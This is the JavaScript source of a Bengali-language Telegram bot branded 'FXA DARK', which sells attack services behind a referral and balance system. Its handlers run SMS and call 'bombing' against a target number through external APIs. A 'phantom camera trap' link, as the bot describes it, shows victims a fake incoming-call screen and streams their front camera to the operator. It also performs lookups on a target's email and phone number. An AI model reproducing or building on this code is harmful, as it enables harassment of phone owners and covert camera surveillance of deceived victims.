    `📞 দেশের কোড: <code>${matched?.code || 'নেই'}</code>\n` +
    `📊 ধরন: <b>${type}</b>\n\n${SEP}\n` +
    `👁 <b>পাবলিক লুকআপ</b>\n` +
    `• WhatsApp: https://wa.me/${digits}\n` +
    `• Truecaller: https://www.truecaller.com/search/${digits}\n\n${SEP}\n` +
    `🔒 <i>শুধুমাত্র পাবলিক / কাঠামোগত তথ্য।</i>`
  );
}

/* ═══════════════════════════════════════════════════════════════
 *  🎯 সার্ভিস হ্যান্ডলার (সম্পূর্ণ বাংলা)
 * ═══════════════════════════════════════════════════════════════ */

async function handleService(cb, svc, chatId, messageId, userId) {
  const u = await getUser(userId);
  switch (svc) {
    case 'gmail': {
      setSession(userId, 'gmail_input');
      return bot.editMessageText(
        `📧 <b>জিমেইল / ইমেইল ইন্টেল</b>\n\n${SEP}\nএকটি ইমেইল ঠিকানা পাঠান।\n\n🔍 <i>শুধু পাবলিক DNS + প্রোফাইল লুকআপ</i>\n${SEP}`,
        { chat_id: chatId, message_id: messageId, parse_mode: 'HTML', reply_markup: backToMainKeyboard() }
      );
    }
    case 'number': {
      setSession(userId, 'number_input');
      return bot.editMessageText(
        `📱 <b>নম্বর ইন্টেল</b>\n\n${SEP}\nদেশের কোডসহ ফোন নম্বর পাঠান।\nউদাহরণ: <code>+8801XXXXXXXXX</code>\n\n🔍 <i>পাবলিক বৈধতা + অপারেটর + প্রোফাইল</i>\n${SEP}`,
        { chat_id: chatId, message_id: messageId, parse_mode: 'HTML', reply_markup: backToMainKeyboard() }
      );
    }
    case 'sms': {
      setSession(userId, 'pin_input_sms');
      return bot.editMessageText(
        `💬 <b>SMS বম্বিং</b>\n\n${SEP}\n🚫 <b>দুঃখিত — এই সার্ভিসটি সবার জন্য উন্মুক্ত নয়</b>\n\n☠️ SMS বম্বিং শুধুমাত্র অনুমোদিত ব্যবহারকারীদের জন্য।\n\n🔐 আনলক করতে অ্যাডমিনের সাথে যোগাযোগ করে PIN নিন।\n\n📩 আনলক করতে আপনার PIN পাঠান।\n${SEP}`,
        { chat_id: chatId, message_id: messageId, parse_mode: 'HTML', reply_markup: backToMainKeyboard() }
      );
    }
    case 'call': {
      setSession(userId, 'pin_input_call');
      return bot.editMessageText(
        `📞 <b>CALL বম্বিং</b>\n\n${SEP}\n🚫 <b>দুঃখিত — এই সার্ভিসটি সবার জন্য উন্মুক্ত নয়</b>\n\n☠️ Call বম্বিং শুধুমাত্র অনুমোদিত ব্যবহারকারীদের জন্য।\n\n🔐 আনলক করতে অ্যাডমিনের সাথে যোগাযোগ করে PIN নিন।\n\n📩 আনলক করতে আপনার PIN পাঠান।\n${SEP}`,
        { chat_id: chatId, message_id: messageId, parse_mode: 'HTML', reply_markup: backToMainKeyboard() }
      );
    }
    case 'camera': {
      const link = `${CONFIG.CAMERA_PAGE_BASE}${userId}`;
      return bot.editMessageText(
        `📷 <b>ক্যামেরা নিরাপত্তা</b>\n\n${SEP}\n☠️ <b>ফ্যান্টম ক্যামেরা ট্র্যাপ</b>\n\n🔗 আপনার ইউনিক ট্র্যাকিং লিংক:\n\n<code>${link}</code>\n\n📌 <b>কীভাবে কাজ করে:</b>\n• ভিক্টিম লিংকটি ব্রাউজারে খুলবে\n• বাস্তবসম্মত ইনকামিং কল স্ক্রিন আসবে\n• "Accept" চাপলে ফ্রন্ট ক্যামেরা সক্রিয় হবে\n• ভিডিও স্ট্রিম অপারেটরের কাছে যাবে\n\n⚠️ <i>শুধুমাত্র সম্মতি / অনুমতি নিয়ে ব্যবহার করুন।</i>\n${SEP}`,
        {
          chat_id: chatId, message_id: messageId, parse_mode: 'HTML',
          reply_markup: {
            inline_keyboard: [
              [{ text: '📷 ক্যামেরা পেজ খুলুন', url: link }],
              [{ text: '↩️ মূল মেনুতে ফিরুন', callback_data: 'back_main' }]
            ]
          }
        }
      );
    }
    case 'balance': {
      const bal = Number(u?.balance || 0).toFixed(2);
      const tx = await query(
        `SELECT amount, type, description, created_at FROM transactions
         WHERE telegram_id=$1 ORDER BY created_at DESC LIMIT 10`, [userId]
      );
      const hist = tx.rows.length
        ? tx.rows.map(r => `• ${r.amount >= 0 ? '➕' : '➖'} <b>${Number(r.amount).toFixed(2)}</b> <i>(${r.type})</i> — ${new Date(r.created_at).toLocaleString()}`).join('\n')
        : '<i>এখনো কোনো লেনদেন হয়নি।</i>';
      return bot.editMessageText(
        `💰 <b>আমার ব্যালেন্স</b>\n\n${SEP}\n💵 বর্তমান ব্যালেন্স: <b>${bal}</b>\n\n${SEP}\n📊 <b>সাম্প্রতিক লেনদেন</b>\n${hist}\n${SEP}`,
        { chat_id: chatId, message_id: messageId, parse_mode: 'HTML', reply_markup: backToMainKeyboard() }
      );
    }
    case 'refer': {
      const botInfo = await bot.getMe();
      const link = `https://t.me/${botInfo.username}?start=${userId}`;
      return bot.editMessageText(
        `🎁 <b>রেফার ও আয়</b>\n\n${SEP}\n🔗 আপনার রেফারেল লিংক:\n<code>${link}</code>\n\n👥 মোট রেফারেল: <b>${u?.referral_count || 0}</b>\n💰 প্রতি রেফারেলে বোনাস: <b>${CONFIG.REFERRAL_BONUS}</b>\n\n${SEP}\nলিংক শেয়ার করুন — প্রতিটি যাচাইকৃত সাইনআপে অটো বোনাস পান।`,
        { chat_id: chatId, message_id: messageId, parse_mode: 'HTML', reply_markup: backToMainKeyboard() }
      );
    }
    case 'bonus': {
      const last = u?.last_daily_bonus ? new Date(u.last_daily_bonus).getTime() : 0;
      const now = Date.now();
      const day = 24 * 60 * 60 * 1000;
      if (last && now - last < day) {
        const waitH = Math.floor((day - (now - last)) / 3600000);
        const waitM = Math.floor(((day - (now - last)) % 3600000) / 60000);
        return bot.editMessageText(
          `🚀 <b>টেলিগ্রাম বোনাস</b>\n\n${SEP}\n⏳ আজ ইতিমধ্যে নেওয়া হয়েছে।\n⏰ পরের বোনাস: <b>${waitH}ঘ ${waitM}মি</b> পরে\n${SEP}`,
          { chat_id: chatId, message_id: messageId, parse_mode: 'HTML', reply_markup: backToMainKeyboard() }
        );
      }
      await addBalance(userId, CONFIG.DAILY_BONUS, 'daily_bonus', 'দৈনিক বোনাস');
      await query(`UPDATE users SET last_daily_bonus=NOW() WHERE telegram_id=$1`, [userId]);
      return bot.editMessageText(
        `🚀 <b>টেলিগ্রাম বোনাস</b>\n\n${SEP}\n✅ <b>সফলভাবে দাবি করা হয়েছে!</b>\n💰 +${CONFIG.DAILY_BONUS} আপনার ব্যালেন্সে যোগ হয়েছে।\n${SEP}`,
        { chat_id: chatId, message_id: messageId, parse_mode: 'HTML', reply_markup: backToMainKeyboard() }
      );
    }
    case 'profile': {
      const joinDate = u?.join_date ? new Date(u.join_date).toLocaleString() : 'নেই';
      const rating = u?.rating ? `${'⭐'.repeat(u.rating)} (${u.rating}/5)` : '<i>রেটিং দেওয়া হয়নি</i>';
      return bot.editMessageText(
        `👤 <b>আমার প্রোফাইল</b>\n\n${SEP}\n🆔 টেলিগ্রাম আইডি: <code>${userId}</code>\n👤 ইউজারনেম: @${u?.username || 'নেই'}\n📝 নাম: ${u?.first_name || 'নেই'}\n💰 ব্যালেন্স: <b>${Number(u?.balance || 0).toFixed(2)}</b>\n👥 রেফারেল: <b>${u?.referral_count || 0}</b>\n📅 যোগদানের তারিখ: ${joinDate}\n⭐ আপনার রেটিং: ${rating}\n${SEP}`,
        { chat_id: chatId, message_id: messageId, parse_mode: 'HTML', reply_markup: backToMainKeyboard() }
      );
    }
    case 'history': {
      const rows = await query(
        `SELECT service, target, result, created_at FROM usage_history
         WHERE telegram_id=$1 ORDER BY created_at DESC LIMIT 15`, [userId]
      );
      const body = rows.rows.length
        ? rows.rows.map(r => `• <b>${r.service}</b> — ${r.target || '-'}\n  <i>${new Date(r.created_at).toLocaleString()}</i>`).join('\n')
        : '<i>এখনো কোনো ব্যবহারের ইতিহাস নেই।</i>';
      return bot.editMessageText(
        `📊 <b>ব্যবহারের ইতিহাস</b>\n\n${SEP}\n${body}\n${SEP}`,
        { chat_id: chatId, message_id: messageId, parse_mode: 'HTML', reply_markup: backToMainKeyboard() }
      );
    }
    case 'help': {
      setSession(userId, 'rating_input');
      return bot.editMessageText(
        `🆘 <b>সাহায্য ও সাপোর্ট</b>\n\n${SEP}\n📩 অ্যাডমিনের সাথে যোগাযোগ: ${ADMIN_IDS.map(id => `<a href="tg://user?id=${id}">অ্যাডমিন ${id}</a>`).join(', ')}\n\n⭐ <b>FXA DARK-কে রেটিং দিন</b>\n১ থেকে ৫ পর্যন্ত একটি সংখ্যা পাঠান।\n${SEP}`,
        { chat_id: chatId, message_id: messageId, parse_mode: 'HTML', reply_markup: backToMainKeyboard() }
      );
    }
    case 'settings': {
      return bot.editMessageText(
        `⚙️ <b>সেটিংস</b>\n\n${SEP}\n🌐 ভাষা: <b>${u?.language === 'en' ? 'English' : 'বাংলা'}</b>\n${SEP}`,
        {
          chat_id: chatId, message_id: messageId, parse_mode: 'HTML',
          reply_markup: {
            inline_keyboard: [
              [{ text: '🇬🇧 English', callback_data: 'set_lang_en' }, { text: '🇧🇩 বাংলা', callback_data: 'set_lang_bn' }],
              [{ text: '↩️ মূল মেনুতে ফিরুন', callback_data: 'back_main' }]
            ]
          }
        }
      );
    }
  }
}

/* ═══════════════════════════════════════════════════════════════
 *  👑 অ্যাডমিন হ্যান্ডলার (সম্পূর্ণ বাংলা)
 * ═══════════════════════════════════════════════════════════════ */

async function handleAdmin(cb, data, chatId, messageId, userId) {
  const backToAdmin = { inline_keyboard: [[{ text: '🔙 অ্যাডমিনে ফিরুন', callback_data: 'adm_menu' }]] };
  if (data === 'adm_menu') return bot.editMessageText(adminMenuText(), { chat_id: chatId, message_id: messageId, parse_mode: 'HTML', reply_markup: adminMenuKeyboard() });
  if (data === 'adm_stats') {
    const total = await query(`SELECT COUNT(*) FROM users`);
    const active = await query(`SELECT COUNT(*) FROM users WHERE is_blocked=FALSE`);
    const blocked = await query(`SELECT COUNT(*) FROM users WHERE is_blocked=TRUE`);
    const verified = await query(`SELECT COUNT(*) FROM users WHERE is_verified=TRUE`);
    const balance = await query(`SELECT COALESCE(SUM(balance),0) AS total FROM users`);
    const tx = await query(`SELECT COUNT(*) FROM transactions`);
    const usage = await query(`SELECT COUNT(*) FROM usage_history`);
    return bot.editMessageText(
      `📊 <b>বট পরিসংখ্যান</b>\n\n${SEP}\n👥 মোট ব্যবহারকারী: <b>${total.rows[0].count}</b>\n🟢 সক্রিয়: <b>${active.rows[0].count}</b>\n🚫 ব্লকড: <b>${blocked.rows[0].count}</b>\n✅ যাচাইকৃত: <b>${verified.rows[0].count}</b>\n💰 মোট ব্যালেন্স: <b>${Number(balance.rows[0].total).toFixed(2)}</b>\n📊 লেনদেন: <b>${tx.rows[0].count}</b>\n📈 ব্যবহার রেকর্ড: <b>${usage.rows[0].count}</b>\n${SEP}`,
      { chat_id: chatId, message_id: messageId, parse_mode: 'HTML', reply_markup: backToAdmin }
    );
  }
  if (data === 'adm_userinfo') { setSession(userId, 'adm_target_user', { action: 'userinfo' }); return bot.editMessageText('👤 <b>ব্যবহারকারীর তথ্য</b>\n\nটেলিগ্রাম ইউজার আইডি পাঠান:', { chat_id: chatId, message_id: messageId, parse_mode: 'HTML', reply_markup: backToAdmin }); }
  if (data === 'adm_block') { setSession(userId, 'adm_target_user', { action: 'block' }); return bot.editMessageText('🚫 <b>ব্লক করুন</b>\n\nটেলিগ্রাম ইউজার আইডি পাঠান:', { chat_id: chatId, message_id: messageId, parse_mode: 'HTML', reply_markup: backToAdmin }); }
  if (data === 'adm_unblock') { setSession(userId, 'adm_target_user', { action: 'unblock' }); return bot.editMessageText('✅ <b>আনব্লক করুন</b>\n\nটেলিগ্রাম ইউজার আইডি পাঠান:', { chat_id: chatId, message_id: messageId, parse_mode: 'HTML', reply_markup: backToAdmin }); }
  if (data === 'adm_addbal' || data === 'adm_rembal') {
    setSession(userId, 'adm_target_user', { action: data === 'adm_addbal' ? 'addbal' : 'rembal' });
    return bot.editMessageText('💰 টেলিগ্রাম ইউজার আইডি পাঠান:', { chat_id: chatId, message_id: messageId, parse_mode: 'HTML', reply_markup: backToAdmin });
  }
  if (data === 'adm_broadcast') { setSession(userId, 'adm_broadcast'); return bot.editMessageText('📢 <b>ব্রডকাস্ট</b>\n\nসব সক্রিয় ব্যবহারকারীদের পাঠানোর জন্য মেসেজ লিখুন:', { chat_id: chatId, message_id: messageId, parse_mode: 'HTML', reply_markup: backToAdmin }); }
  if (data === 'adm_referral') {
    const r = await query(`SELECT COUNT(*) AS c FROM users WHERE referred_by IS NOT NULL`);
    return bot.editMessageText(`🎁 <b>রেফারেল ব্যবস্থাপনা</b>\n\n${SEP}\n👥 রেফার্ড ব্যবহারকারী: <b>${r.rows[0].c}</b>\n💰 রেফারেল বোনাস: <b>${CONFIG.REFERRAL_BONUS}</b>\n${SEP}`, { chat_id: chatId, message_id: messageId, parse_mode: 'HTML', reply_markup: backToAdmin });
  }
  if (data === 'adm_bonus') return bot.editMessageText(`🚀 <b>বোনাস ব্যবস্থাপনা</b>\n\n${SEP}\n💰 দৈনিক বোনাস: <b>${CONFIG.DAILY_BONUS}</b>\n⏱ কুলডাউন: ২৪ ঘণ্টা\n${SEP}`, { chat_id: chatId, message_id: messageId, parse_mode: 'HTML', reply_markup: backToAdmin });
  if (data === 'adm_channels') {
    const ch1Link = await getSetting('ch1_link', CONFIG.CHANNEL_1_LINK);
    const ch2Link = await getSetting('ch2_link', CONFIG.CHANNEL_2_LINK);
    return bot.editMessageText(
      `📡 <b>চ্যানেল ব্যবস্থাপনা</b>\n\n${SEP}\n📢 চ্যানেল ০১: <code>${ch1Link}</code>\n\n📢 চ্যানেল ০২: <code>${ch2Link}</code>\n${SEP}`,
      { chat_id: chatId, message_id: messageId, parse_mode: 'HTML', reply_markup: { inline_keyboard: [
        [{ text: '✏️ চ্যানেল ০১ এডিট', callback_data: 'adm_ch_edit:ch1_link' }],
        [{ text: '✏️ চ্যানেল ০২ এডিট', callback_data: 'adm_ch_edit:ch2_link' }],
        [{ text: '🔙 অ্যাডমিনে ফিরুন', callback_data: 'adm_menu' }]
      ] } }
    );
  }
  if (data === 'adm_rating') {
    const total = await query(`SELECT COUNT(*) AS c, COALESCE(AVG(stars),0) AS a FROM ratings`);
    const editable = await getSetting('rating_editable', '0');
    return bot.editMessageText(
      `⭐ <b>স্টার রেটিং ব্যবস্থাপনা</b>\n\n${SEP}\n📊 মোট রেটিং: <b>${total.rows[0].c}</b>\n⭐ গড়: <b>${Number(total.rows[0].a).toFixed(2)}</b>\n✏️ এডিটযোগ্য: <b>${editable === '1' ? 'হ্যাঁ' : 'না'}</b>\n${SEP}`,
      { chat_id: chatId, message_id: messageId, parse_mode: 'HTML', reply_markup: { inline_keyboard: [
        [{ text: editable === '1' ? '🔒 রেটিং লক করুন' : '✏️ রেটিং এডিট চালু করুন', callback_data: 'adm_toggle_rating' }],
        [{ text: '🔙 অ্যাডমিনে ফিরুন', callback_data: 'adm_menu' }]
      ] } }
    );
  }
  if (data === 'adm_usage') {
    const r = await query(`SELECT service, COUNT(*) AS c FROM usage_history GROUP BY service ORDER BY c DESC LIMIT 20`);
    const body = r.rows.length ? r.rows.map(x => `• ${x.service}: <b>${x.c}</b>`).join('\n') : '<i>এখনো কোনো ব্যবহার হয়নি।</i>';
    return bot.editMessageText(`📊 <b>ব্যবহারের ইতিহাস (গ্লোবাল)</b>\n\n${SEP}\n${body}\n${SEP}`, { chat_id: chatId, message_id: messageId, parse_mode: 'HTML', reply_markup: backToAdmin });
  }
  if (data === 'adm_services') {
    const keys = ['svc_gmail','svc_number','svc_sms','svc_call','svc_camera','svc_balance','svc_refer','svc_bonus','svc_profile','svc_history','svc_help','svc_settings'];
    const labels = {
      svc_gmail: 'জিমেইল', svc_number: 'নম্বর', svc_sms: 'এসএমএস',
      svc_call: 'কল', svc_camera: 'ক্যামেরা', svc_balance: 'ব্যালেন্স',
      svc_refer: 'রেফারেল', svc_bonus: 'বোনাস', svc_profile: 'প্রোফাইল',
      svc_history: 'ইতিহাস', svc_help: 'সাপোর্ট', svc_settings: 'সেটিংস'
    };
    const kb = [];
    for (const k of keys) {
      const v = await getSetting(k, '1');
      kb.push([{ text: `${v === '1' ? '🟢' : '🔴'} ${labels[k]}`, callback_data: `adm_svc_toggle:${k}` }]);
    }
    kb.push([{ text: '🔙 অ্যাডমিনে ফিরুন', callback_data: 'adm_menu' }]);
    return bot.editMessageText(`🎛 <b>সার্ভিস চালু/বন্ধ</b>\n\n${SEP}\nচালু/বন্ধ করতে ট্যাপ করুন:\n${SEP}`, { chat_id: chatId, message_id: messageId, parse_mode: 'HTML', reply_markup: { inline_keyboard: kb } });
  }
  if (data === 'adm_api') {
    const smsUrl = CONFIG.SMS_API_URL || 'সেট নেই';
    const smsKey = CONFIG.SMS_API_KEY ? '✅ সেট' : '❌ সেট নেই';
    const callUrl = CONFIG.CALL_API_URL || 'সেট নেই';
    const callKey = CONFIG.CALL_API_KEY ? '✅ সেট' : '❌ সেট নেই';
    return bot.editMessageText(`🔌 <b>API ব্যবস্থাপনা</b>\n\n${SEP}\n📩 SMS URL: <code>${smsUrl}</code>\n🔑 SMS KEY: <b>${smsKey}</b>\n\n📞 Call URL: <code>${callUrl}</code>\n🔑 Call KEY: <b>${callKey}</b>\n${SEP}`, { chat_id: chatId, message_id: messageId, parse_mode: 'HTML', reply_markup: backToAdmin });
  }
}

/* ═══════════════════════════════════════════════════════════════
 *  🤖 বট হ্যান্ডলার
 * ═══════════════════════════════════════════════════════════════ */

function attachBotHandlers() {

  bot.onText(/\/start(?: (.+))?/, async (msg, match) => {
    const chatId = msg.chat.id;
    const userId = msg.from.id;
    const refPayload = match && match[1] ? match[1].trim() : null;
    try {
      await ensureUserWithReferral(msg, refPayload);
      const u = await getUser(userId);
      if (u?.is_blocked) return bot.sendMessage(chatId, '🚫 <b>প্রবেশ নিষিদ্ধ</b>\n\nআপনার অ্যাকাউন্ট অ্যাডমিন কর্তৃক ব্লক করা হয়েছে।', { parse_mode: 'HTML' });
      await openWelcomeScreen(chatId);
    } catch (err) {
      console.error('/start ত্রুটি:', err);
      bot.sendMessage(chatId, '⚠️ একটি ত্রুটি ঘটেছে। আবার চেষ্টা করুন।').catch(() => {});
    }
  });

  bot.onText(/\/admin/, async (msg) => {
    if (!isAdmin(msg.from.id)) return bot.sendMessage(msg.chat.id, '🚫 শুধুমাত্র অ্যাডমিনের জন্য।');
    bot.sendMessage(msg.chat.id, adminMenuText(), { parse_mode: 'HTML', reply_markup: adminMenuKeyboard() });
  });

  bot.on('callback_query', async (cb) => {
    const userId = cb.from.id;
    const chatId = cb.message.chat.id;
    const messageId = cb.message.message_id;
    const data = cb.data || '';

    try {
      await bot.answerCallbackQuery(cb.id).catch(() => {});
      if (data === 'noop') return;

      const u = await getUser(userId);
      if (u?.is_blocked) return bot.answerCallbackQuery(cb.id, { text: '🚫 আপনি ব্লকড।', show_alert: true }).catch(() => {});

      if (data === 'verify_join') {
        const m = await checkMembership(userId);
        if (m.ch1Error === 'PRIVATE_LINK' || m.ch2Error === 'PRIVATE_LINK') {
          return bot.answerCallbackQuery(cb.id, { text: '⚠️ চ্যানেল লিংকটি প্রাইভেট। অ্যাডমিনকে পাবলিক @username লিংক দিতে বলুন।', show_alert: true });
        }
        if (!m.ch1 || !m.ch2) {
          return bot.answerCallbackQuery(cb.id, { text: '⚠️ প্রবেশ নিষিদ্ধ!\n\n☠️ প্রথমে উভয় চ্যানেলে যোগ দিন!', show_alert: true });
        }
        await query(`UPDATE users SET is_verified=TRUE WHERE telegram_id=$1`, [userId]);
        await bot.answerCallbackQuery(cb.id, { text: '✅ যাচাইকরণ সফল!\n\n☠️ FXA DARK কমান্ড সেন্টারে স্বাগতম।', show_alert: true });
        return openVerifiedMainMenu(chatId, messageId);
      }

      if (data === 'back_welcome') return backToWelcome(chatId, messageId);
      if (data === 'back_main') { clearSession(userId); return openVerifiedMainMenu(chatId, messageId); }

      if (data.startsWith('set_lang_')) {
        const lang = data.replace('set_lang_', '');
        await query(`UPDATE users SET language=$1 WHERE telegram_id=$2`, [lang, userId]);
        return openVerifiedMainMenu(chatId, messageId);
      }

      if (data.startsWith('svc_')) {
        const m = await checkMembership(userId);
        if (!m.ch1 || !m.ch2) {
          return bot.answerCallbackQuery(cb.id, { text: '⚠️ প্রবেশ নিষিদ্ধ!\n\n☠️ প্রথমে উভয় চ্যানেলে যোগ দিন!', show_alert: true });
        }
        const svcKey = data.replace('svc_', '');
        const map = { gmail: 'svc_gmail', number: 'svc_number', sms: 'svc_sms', call: 'svc_call', camera: 'svc_camera', balance: 'svc_balance', refer: 'svc_refer', bonus: 'svc_bonus', profile: 'svc_profile', history: 'svc_history', help: 'svc_help', settings: 'svc_settings' };
        const settingKey = map[svcKey];
        if (settingKey) {
          const enabled = await getSetting(settingKey, '1');
          if (enabled !== '1') return bot.answerCallbackQuery(cb.id, { text: '⚠️ সার্ভিসটি বন্ধ আছে।', show_alert: true });
        }
        return handleService(cb, svcKey, chatId, messageId, userId);
      }

      if (data.startsWith('adm_')) {
        if (!isAdmin(userId)) return bot.answerCallbackQuery(cb.id, { text: '🚫 শুধুমাত্র অ্যাডমিন।', show_alert: true });
        if (data.startsWith('adm_ch_edit:')) {
          const key = data.split(':')[1];
          setSession(userId, 'adm_channel_edit', { key });
          return bot.editMessageText(`✏️ <code>${key}</code>-এর নতুন মান পাঠান:\n<i>উদাহরণ: https://t.me/YourChannel</i>`, { chat_id: chatId, message_id: messageId, parse_mode: 'HTML', reply_markup: { inline_keyboard: [[{ text: '🔙 ফিরুন', callback_data: 'adm_channels' }]] } });
        }
        if (data.startsWith('adm_api_edit:')) {
          const key = data.split(':')[1];
          setSession(userId, 'adm_api_edit', { key });
          return bot.editMessageText(`✏️ <code>${key}</code>-এর নতুন মান পাঠান:`, { chat_id: chatId, message_id: messageId, parse_mode: 'HTML', reply_markup: { inline_keyboard: [[{ text: '🔙 ফিরুন', callback_data: 'adm_api' }]] } });
        }
        if (data.startsWith('adm_svc_toggle:')) {
          const key = data.split(':')[1];
          const cur = await getSetting(key, '1');
          await setSetting(key, cur === '1' ? '0' : '1');
          return handleAdmin(cb, 'adm_services', chatId, messageId, userId);
        }
        if (data === 'adm_toggle_rating') {
          const cur = await getSetting('rating_editable', '0');
          await setSetting('rating_editable', cur === '1' ? '0' : '1');
          return handleAdmin(cb, 'adm_rating', chatId, messageId, userId);
        }
        return handleAdmin(cb, data, chatId, messageId, userId);
      }
    } catch (err) {
      console.error('Callback ত্রুটি:', err);
      bot.answerCallbackQuery(cb.id, { text: '⚠️ একটি ত্রুটি ঘটেছে।', show_alert: true }).catch(() => {});
    }
  });

  bot.on('message', async (msg) => {
    if (!msg.text || msg.text.startsWith('/')) return;
    const userId = msg.from.id;
    const chatId = msg.chat.id;
    const session = getSession(userId);
    if (!session) return;

    try {
      const u = await getUser(userId);
      if (u?.is_blocked) return;

      switch (session.action) {
        case 'pin_input_sms':
        case 'pin_input_call': {
          const entered = msg.text.trim().toUpperCase();
          if (entered === CONFIG.ADMIN_PIN.toUpperCase() || isAdmin(userId)) {
            clearSession(userId);
            setSession(userId, session.action === 'pin_input_sms' ? 'sms_input' : 'call_input');
            const kind = session.action === 'pin_input_sms' ? 'SMS বম্বিং' : 'Call বম্বিং';
            return bot.sendMessage(chatId, `✅ <b>আনলক হয়েছে — ${kind}</b>\n\n${SEP}\n⚠️ <i>টার্গেট নম্বর পাঠান। শুধুমাত্র অনুমতি নিয়ে ব্যবহার করুন।</i>\n${SEP}`, { parse_mode: 'HTML', reply_markup: backToMainKeyboard() });
          }
          clearSession(userId);
          return bot.sendMessage(chatId, `❌ <b>ভুল PIN</b>\n\nএই সার্ভিসের জন্য অ্যাডমিন অনুমোদন প্রয়োজন।\nসাপোর্টে যোগাযোগ করুন।`, { parse_mode: 'HTML', reply_markup: backToMainKeyboard() });
        }
        case 'gmail_input': {
          clearSession(userId);
          const email = msg.text.trim();
          if (!/^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(email)) return bot.sendMessage(chatId, '⚠️ ভুল ইমেইল ফরম্যাট।', { reply_markup: backToMainKeyboard() });
          const domain = email.split('@')[1].toLowerCase();
          await processingAnimation(chatId);
          const info = await analyzeEmail(email, domain);
          await logUsage(userId, 'জিমেইল তথ্য', email, 'OK');
          return bot.sendMessage(chatId, info, { parse_mode: 'HTML', reply_markup: backToMainKeyboard() });
        }
        case 'number_input': {
          clearSession(userId);
          const clean = msg.text.trim().replace(/[^\d+]/g, '');
          if (clean.length < 7) return bot.sendMessage(chatId, '⚠️ ভুল নম্বর। দেশের কোডসহ পাঠান।', { parse_mode: 'HTML', reply_markup: backToMainKeyboard() });
          await processingAnimation(chatId);
          const info = analyzeNumber(clean);
          await logUsage(userId, 'নম্বর তথ্য', clean, 'OK');
          return bot.sendMessage(chatId, info, { parse_mode: 'HTML', reply_markup: backToMainKeyboard() });
        }
        case 'sms_input': {
          clearSession(userId);
          if (!CONFIG.SMS_API_URL || !CONFIG.SMS_API_KEY) return bot.sendMessage(chatId, '⚠️ <b>SMS API — কনফিগার করা হয়নি</b>', { parse_mode: 'HTML', reply_markup: backToMainKeyboard() });
          const rl = await checkRateLimit(userId, 'sms');
          if (!rl.ok) return bot.sendMessage(chatId, `⏱ অপেক্ষা করুন <b>${rl.wait} সেকেন্ড</b>`, { parse_mode: 'HTML', reply_markup: backToMainKeyboard() });
          const number = msg.text.trim().replace(/[^\d+]/g, '');
          if (number.length < 7) return bot.sendMessage(chatId, '⚠️ ভুল নম্বর।', { reply_markup: backToMainKeyboard() });
          try {
            const r = await axios.post(CONFIG.SMS_API_URL, { to: number, message: 'FXA DARK TEST' }, { headers: { Authorization: `Bearer ${CONFIG.SMS_API_KEY}` }, timeout: 10000 });
            await markRateLimit(userId, 'sms');
            await logUsage(userId, 'SMS বম্বিং', number, 'পাঠানো হয়েছে');
            return bot.sendMessage(chatId, `✅ <b>SMS পাঠানো হয়েছে</b>\n📱 নম্বর: <code>${number}</code>\n📡 স্ট্যাটাস: ${r.status}`, { parse_mode: 'HTML', reply_markup: backToMainKeyboard() });
          } catch (e) {
            await logUsage(userId, 'SMS বম্বিং', number, 'ব্যর্থ');
            return bot.sendMessage(chatId, `❌ <b>SMS ত্রুটি</b>\n${e.response?.data?.message || e.message}`, { parse_mode: 'HTML', reply_markup: backToMainKeyboard() });
          }
        }
        case 'call_input': {
          clearSession(userId);
          if (!CONFIG.CALL_API_URL || !CONFIG.CALL_API_KEY) return bot.sendMessage(chatId, '⚠️ <b>Call API — কনফিগার করা হয়নি</b>', { parse_mode: 'HTML', reply_markup: backToMainKeyboard() });
          const rl = await checkRateLimit(userId, 'call');
          if (!rl.ok) return bot.sendMessage(chatId, `⏱ অপেক্ষা করুন <b>${rl.wait} সেকেন্ড</b>`, { parse_mode: 'HTML', reply_markup: backToMainKeyboard() });
          const number = msg.text.trim().replace(/[^\d+]/g, '');
          if (number.length < 7) return bot.sendMessage(chatId, '⚠️ ভুল নম্বর।', { reply_markup: backToMainKeyboard() });
          try {
            const r = await axios.post(CONFIG.CALL_API_URL, { to: number, action: 'test' }, { headers: { Authorization: `Bearer ${CONFIG.CALL_API_KEY}` }, timeout: 10000 });
            await markRateLimit(userId, 'call');
            await logUsage(userId, 'Call বম্বিং', number, 'পাঠানো হয়েছে');
            return bot.sendMessage(chatId, `✅ <b>কল শুরু হয়েছে</b>\n📱 নম্বর: <code>${number}</code>\n📡 স্ট্যাটাস: ${r.status}`, { parse_mode: 'HTML', reply_markup: backToMainKeyboard() });
          } catch (e) {
            await logUsage(userId, 'Call বম্বিং', number, 'ব্যর্থ');
            return bot.sendMessage(chatId, `❌ <b>কল ত্রুটি</b>\n${e.response?.data?.message || e.message}`, { parse_mode: 'HTML', reply_markup: backToMainKeyboard() });
          }
        }
        case 'rating_input': {
          clearSession(userId);
          const stars = parseInt(msg.text.trim(), 10);
          if (isNaN(stars) || stars < 1 || stars > 5) return bot.sendMessage(chatId, '⚠️ ১ থেকে ৫ পর্যন্ত একটি সংখ্যা পাঠান।', { reply_markup: backToMainKeyboard() });
          const editable = (await getSetting('rating_editable', '0')) === '1';
          const existing = await query(`SELECT id FROM ratings WHERE telegram_id=$1`, [userId]);
          if (existing.rows.length > 0 && !editable) return bot.sendMessage(chatId, '⚠️ রেটিং অ্যাডমিন কর্তৃক লক করা আছে।', { reply_markup: backToMainKeyboard() });
          if (existing.rows.length > 0) await query(`UPDATE ratings SET stars=$1, created_at=NOW() WHERE telegram_id=$2`, [stars, userId]);
          else await query(`INSERT INTO ratings(telegram_id, stars) VALUES($1,$2)`, [userId, stars]);
          await query(`UPDATE users SET rating=$1, rating_at=NOW() WHERE telegram_id=$2`, [stars, userId]);
          return bot.sendMessage(chatId, `⭐ <b>ধন্যবাদ!</b>\nআপনি রেটিং দিয়েছেন: ${'⭐'.repeat(stars)} (${stars}/5)`, { parse_mode: 'HTML', reply_markup: backToMainKeyboard() });
        }
        case 'adm_target_user': {
          const targetId = parseInt(msg.text.trim(), 10);
          if (isNaN(targetId)) { clearSession(userId); return bot.sendMessage(chatId, '⚠️ ভুল আইডি।'); }
          const target = await getUser(targetId);
          if (!target) { clearSession(userId); return bot.sendMessage(chatId, '⚠️ ব্যবহারকারী পাওয়া যায়নি।'); }
          const action = session.data.action;
          if (action === 'addbal' || action === 'rembal') {
            setSession(userId, 'adm_balance_amount', { action: action === 'addbal' ? 'add' : 'remove', targetId });
            return bot.sendMessage(chatId, `💰 <code>${targetId}</code>-এ ${action === 'addbal' ? 'যোগ' : 'কাটার'} পরিমাণ পাঠান:`, { parse_mode: 'HTML' });
          }
